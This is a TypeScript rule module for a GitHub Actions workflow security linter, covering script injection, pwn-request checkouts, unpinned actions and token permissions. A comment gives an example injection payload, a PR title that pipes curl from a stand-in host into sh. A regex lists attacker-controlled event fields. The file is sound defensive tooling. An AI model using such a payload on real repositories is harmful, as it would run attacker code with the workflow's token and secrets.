import { isMap, isScalar, isSeq } from 'yaml';
import { text, type Finding, type Severity, type Workflow } from '../workflow.js';

export type Rule = {
  id: string;
  severity: Severity;
  title: string;
  /** Why it matters and how to fix it; shown in SARIF and `wfguard rules`. */
  help: string;
  check: (workflow: Workflow) => Finding[];
};

const FULL_SHA = /@[0-9a-f]{40}$/;
const PRIVILEGED_TRIGGERS = ['pull_request_target', 'workflow_run', 'issue_comment'];
const PR_TRIGGERS = ['pull_request', 'pull_request_target'];

/**
 * Expressions an outside contributor controls, matched after `normalize`. Interpolated into a shell
 * script, any of them can run commands with the workflow's token: a PR titled `"; curl evil.sh | sh #`
 * is enough. `inputs.*` is not listed: dispatch inputs need write access, and values a caller passes
 * to a reusable workflow are not traced.
 */
export const UNTRUSTED_CONTEXT =
  /\bgithub\.(head_ref|event\.(issue\.(title|body)|pull_request\.(title|body|head\.(ref|label)|head\.repo\.(default_branch|description|homepage))|comment\.body|review\.body|review_comment\.body|discussion\.(title|body)|discussion_comment\.body|pages\.\*\.page_name|commits\.\*\.(message|author\.(email|name)|committer\.(email|name))|head_commit\.(message|author\.(email|name)|committer\.(email|name))|workflow_run\.(head_branch|head_commit\.(message|author\.(email|name)|committer\.(email|name))|display_title|head_repository\.description|pull_requests\.\*\.head\.ref)|release\.(name|body)))/;

/** Serialising an event object includes every attacker-controlled field in it. */
const WHOLE_EVENT =
  /\btojson\(github\.event(\.(issue|pull_request|comment|review|review_comment|discussion|discussion_comment|head_commit|commits|workflow_run|release|pages))?\)/i;

const EXPRESSION = /\$\{\{([\s\S]*?)\}\}/g;

/** `github.event['Pull_Request'] ['title']` and `commits[0]` become `github.event.pull_request.title` and `commits.*`;
 * GitHub matches property names case-insensitively. */
export function normalize(expression: string): string {
  return expression
    .toLowerCase()
    .replace(/\s+/g, '')
    .replace(/\[(['"])([^'"\]]+)\1\]/g, '.$2')
    .replace(/\[[^\]]*\]/g, '.*');
}

function untrustedExpressions(script: string): Array<{ raw: string; expression: string }> {
  return [...script.matchAll(EXPRESSION)]
    .map((match) => ({ raw: match[0], expression: match[1]?.trim() ?? '' }))
    .filter(({ expression }) => {
      const normalized = normalize(expression);
      return UNTRUSTED_CONTEXT.test(normalized) || WHOLE_EVENT.test(normalized);
    });
}

/** `${{ false }}` and `false` mean the same to GitHub. */
function literal(value: string | undefined): string | undefined {
  const match = value?.match(/^\$\{\{\s*(.*?)\s*\}\}$/);
  return match ? match[1] : value;
}

function uses(workflow: Workflow): Array<{ ref: string; node: unknown }> {
  return workflow.jobs.flatMap((job) => [
    ...(job.uses ? [{ ref: job.uses, node: job.node.get('uses', true) }] : []),
    ...job.steps.flatMap((step) => (step.uses ? [{ ref: step.uses, node: step.node.get('uses', true) }] : [])),
  ]);
}

const isCheckout = (ref: string | null) => ref !== null && /^actions\/checkout@/i.test(ref);

export const RULES: Rule[] = [
  {
    id: 'unpinned-action',
    severity: 'error',
    title: 'Action or reusable workflow is not pinned to a commit SHA',
    help: 'Tags and branches can be moved to new code at any time, as in the tj-actions/changed-files compromise. Pin to a full 40-character commit SHA and keep the tag in a comment (`uses: actions/checkout@<sha> # v4.2.2`). `wfguard pin` does this for you.',
    check: (workflow) =>
      uses(workflow).flatMap(({ ref, node }) => {
        if (ref.startsWith('./')) return [];
        if (ref.startsWith('docker://')) {
          return ref.includes('@sha256:')
            ? []
            : [
                workflow.finding(
                  'unpinned-action',
                  'error',
                  `Docker image ${ref} is not pinned to a digest`,
                  workflow.locate(node),
                ),
              ];
        }
        return FULL_SHA.test(ref)
          ? []
          : [
              workflow.finding(
                'unpinned-action',
                'error',
                `${ref} is not pinned to a commit SHA`,
                workflow.locate(node),
              ),
            ];
      }),
  },
  {
    id: 'missing-permissions',
    severity: 'warning',
    title: 'GITHUB_TOKEN permissions are not declared',
    help: 'Without a `permissions` block the token gets the repository default, which is often read-write for everything. Declare `permissions: {}` or `contents: read` at the top and grant more per job.',
    check: (workflow) => {
      if (workflow.root.has('permissions')) return [];
      return workflow.jobs
        .filter((job) => !job.node.has('permissions'))
        .map((job) =>
          workflow.finding(
            'missing-permissions',
            'warning',
            `Job "${job.id}" runs with the default token permissions; declare them at the workflow or job level`,
            workflow.locate(job.key),
          ),
        );
    },
  },
  {
    id: 'excessive-permissions',
    severity: 'error',
    title: 'write-all permissions',
    help: '`write-all` hands every scope to every step, including third-party actions. Grant only the scopes a job needs, at job level.',
    check: (workflow) => {
      const scopes = [
        { node: workflow.root.get('permissions', true), where: 'The workflow' },
        ...workflow.jobs.map((job) => ({ node: job.node.get('permissions', true), where: `Job "${job.id}"` })),
      ];
      return scopes
        .filter(({ node }) => isScalar(node) && node.value === 'write-all')
        .map(({ node, where }) =>
          workflow.finding(
            'excessive-permissions',
            'error',
            `${where} grants write-all permissions`,
            workflow.locate(node),
          ),
        );
    },
  },
  {
    id: 'script-injection',
    severity: 'error',
    title: 'Untrusted input interpolated into a script',
    help: '`${{ }}` is replaced before the shell runs, so attacker-controlled text becomes code. Pass it through an environment variable instead: `env: { TITLE: ${{ github.event.pull_request.title }} }` and use `"$TITLE"`.',
    check: (workflow) =>
      workflow.jobs.flatMap((job) =>
        job.steps.flatMap((step) => {
          const scripts = [
            ...(step.run ? [{ script: step.run, node: step.node.get('run', true) }] : []),
            ...(step.uses?.toLowerCase().startsWith('actions/github-script@') && step.with['script']
              ? [{ script: step.with['script'], node: step.node.getIn(['with', 'script'], true) }]
              : []),
          ];
          return scripts.flatMap(({ script, node }) => {
            const seen = new Map<string, number>();
            return untrustedExpressions(script).map(({ raw, expression }) => {
              const occurrence = seen.get(raw) ?? 0;
              seen.set(raw, occurrence + 1);
              return workflow.finding(
                'script-injection',
                'error',
                `Job "${job.id}" interpolates \${{ ${expression} }} into a script; pass it through env instead`,
                workflow.locateText(node, raw, occurrence),
              );
            });
          });
        }),
      ),
  },
  {
    id: 'dangerous-checkout',
    severity: 'error',
    title: 'Privileged trigger checks out pull request code',
    help: '`pull_request_target`, `workflow_run` and `issue_comment` run with secrets and a write token. Checking out the PR head and building it runs the attacker\'s code with those privileges ("pwn request"). Use `pull_request` for building untrusted code, or keep the privileged job away from the checked-out files. A reusable workflow (`workflow_call`) inherits its caller\'s event and privileges, so the same applies when a privileged workflow calls it.',
    check: (workflow) => {
      const privileged = PRIVILEGED_TRIGGERS.some((trigger) => workflow.triggers.has(trigger));
      const reusable = workflow.triggers.has('workflow_call');
      if (!privileged && !reusable) return [];
      return workflow.jobs.flatMap((job) =>
        job.steps
          .filter((step) => isCheckout(step.uses))
          .filter((step) => {
            const ref = normalize(step.with['ref'] ?? '');
            return (
              /github\.(head_ref|event\.(pull_request\.(head|merge_commit_sha)|workflow_run\.head)|event\.number)|refs\/pull\//.test(
                ref,
              ) || normalize(step.with['repository'] ?? '').includes('pull_request.head')
            );
          })
          .map((step) =>
            privileged
              ? workflow.finding(
                  'dangerous-checkout',
                  'error',
                  `Job "${job.id}" checks out pull request code in a privileged workflow`,
                  workflow.locate(step.node),
                )
              : workflow.finding(
                  'dangerous-checkout',
                  'warning',
                  `Job "${job.id}" checks out pull request code in a reusable workflow; it is privileged when called from pull_request_target`,
                  workflow.locate(step.node),
                ),
          ),
      );
    },
  },
  {
    id: 'secrets-inherit',
    severity: 'warning',
    title: 'All secrets passed to a reusable workflow',
    help: '`secrets: inherit` gives the called workflow every secret of the caller, including ones it never uses. Pass the secrets it needs by name.',
    check: (workflow) =>
      workflow.jobs
        .filter((job) => text(job.node.get('secrets', true)) === 'inherit')
        .map((job) =>
          workflow.finding(
            'secrets-inherit',
            'warning',
            `Job "${job.id}" passes all secrets to ${job.uses ?? 'a reusable workflow'}`,
            workflow.locateKey(job.node, 'secrets'),
          ),
        ),
  },
  {
    id: 'checkout-persist-credentials',
    severity: 'warning',
    title: 'Checkout leaves the token in .git/config',
    help: '`actions/checkout` stores the token in the repository config by default, where every later step (and anything uploaded as an artifact) can read it. Set `persist-credentials: false` unless a later step pushes.',
    check: (workflow) =>
      workflow.jobs.flatMap((job) =>
        job.steps
          .filter((step) => isCheckout(step.uses) && literal(step.with['persist-credentials']) !== 'false')
          .map((step) =>
            workflow.finding(
              'checkout-persist-credentials',
              'warning',
              `Job "${job.id}" checks out without persist-credentials: false`,
              workflow.locate(step.node),
            ),
          ),
      ),
  },
  {
    id: 'self-hosted-on-pull-request',
    severity: 'warning',
    title: 'Self-hosted runner reachable from pull requests',
    help: 'Code from a fork can run on a self-hosted runner and persist there across jobs. Use GitHub-hosted or ephemeral runners for pull requests.',
    check: (workflow) => {
      if (!PR_TRIGGERS.some((trigger) => workflow.triggers.has(trigger))) return [];
      return workflow.jobs.flatMap((job) => {
        const runsOn = job.node.get('runs-on', true);
        const labelNode = isMap(runsOn) ? runsOn.get('labels', true) : runsOn;
        const labels = isSeq(labelNode) ? labelNode.items.map(text) : [text(labelNode)];
        return labels.includes('self-hosted')
          ? [
              workflow.finding(
                'self-hosted-on-pull-request',
                'warning',
                `Job "${job.id}" runs pull request code on a self-hosted runner`,
                workflow.locate(runsOn),
              ),
            ]
          : [];
      });
    },
  },
  {
    id: 'missing-timeout',
    severity: 'note',
    title: 'Job has no timeout',
    help: 'A hung job runs for six hours by default and blocks runners and merges. Set `timeout-minutes` to a few times the normal duration.',
    check: (workflow) =>
      workflow.jobs
        .filter((job) => !job.uses && !job.node.has('timeout-minutes'))
        .map((job) =>
          workflow.finding(
            'missing-timeout',
            'note',
            `Job "${job.id}" has no timeout-minutes`,
            workflow.locate(job.key),
          ),
        ),
  },
];

export const RULE_IDS = RULES.map((rule) => rule.id);
